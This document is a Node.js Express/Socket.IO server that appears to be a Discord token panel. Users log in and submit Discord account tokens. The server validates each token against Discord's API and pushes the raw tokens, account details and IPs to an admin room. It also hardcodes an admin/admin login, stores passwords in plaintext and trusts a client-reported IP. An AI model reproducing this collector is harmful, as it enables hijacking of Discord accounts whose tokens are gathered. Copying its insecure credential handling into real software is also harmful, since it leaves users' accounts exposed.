const express = require('express');
const http = require('http');
const { Server } = require("socket.io");
const path = require('path');
const fetch = require('node-fetch');

const app = express();
const server = http.createServer(app);
const io = new Server(server);

app.set('trust proxy', true);

const PORT = process.env.PORT || 3000;

app.use(express.static(path.join(__dirname, 'public')));

let sessions = {}; 
let users = {
    'admin': { username: 'admin', password: 'admin', isAdmin: true }
};

io.on('connection', (socket) => {
    console.log(`A user connected: ${socket.id}`);

    socket.on('register', (data) => {
        const { username, password } = data;
        if (users[username]) {
            socket.emit('registerFailed', { message: 'Username already taken.' });
        } else {
            users[username] = { username, password, isAdmin: false };
            console.log(`New user registered: ${username}`);
            socket.emit('registerSuccess', { message: 'Registration successful! Please log in.' });
        }
    });

    socket.on('login', (data) => {
        const { username, password, publicIp } = data;
        const user = users[username];

        if (user && user.password === password) {
            sessions[socket.id] = {
                username: user.username,
                isAdmin: user.isAdmin,
                ip: publicIp || 'N/A', // Use the IP sent from the client
                loginTime: Date.now(),
                tokenCount: 0,
                tokens: [],
                discordUsers: []
            };

            if (user.isAdmin) socket.join('admins');
            
            socket.emit('loginSuccess', { user: sessions[socket.id] });
            broadcastSessionUpdates();
        } else {
            socket.emit('loginFailed', { message: 'Invalid username or password.' });
        }
    });
    
    socket.on('updateTokens', async (data) => {
        const session = sessions[socket.id];
        if (!session) return;
        const tokens = data.tokens || [];
        session.tokens = tokens;
        session.tokenCount = tokens.length;
        const validationPromises = tokens.map(token => fetchDiscordUserData(token));
        const results = await Promise.all(validationPromises);
        session.discordUsers = results.filter(Boolean);
        broadcastSessionUpdates();
    });

    socket.on('admin:terminateSession', (data) => {
        const adminSession = sessions[socket.id];
        if (!adminSession || !adminSession.isAdmin) return;
        const { sessionId } = data;
        const targetSocket = io.sockets.sockets.get(sessionId);
        if (targetSocket) {
            targetSocket.emit('forceLogout', {});
            targetSocket.disconnect();
        }
        delete sessions[sessionId];
        broadcastSessionUpdates();
    });

    const handleDisconnect = () => {
        if (sessions[socket.id]) {
            console.log(`User ${sessions[socket.id].username} disconnected/logged out.`);
            delete sessions[socket.id];
            broadcastSessionUpdates();
        }
    };
    socket.on('disconnect', handleDisconnect);
    socket.on('logout', handleDisconnect);
});

function broadcastSessionUpdates() {
    const userSessions = Object.fromEntries(
        Object.entries(sessions).filter(([id, session]) => !session.isAdmin)
    );
    io.to('admins').emit('sessionUpdate', userSessions);
}

async function fetchDiscordUserData(token) {
    try {
        const res = await fetch("https://discord.com/api/v9/users/@me", { headers: { Authorization: token } });
        return res.ok ? await res.json() : null;
    } catch (e) {
        return null;
    }
}

server.listen(PORT, () => {
    console.log(`Server is running on http://localhost:${PORT}`);
});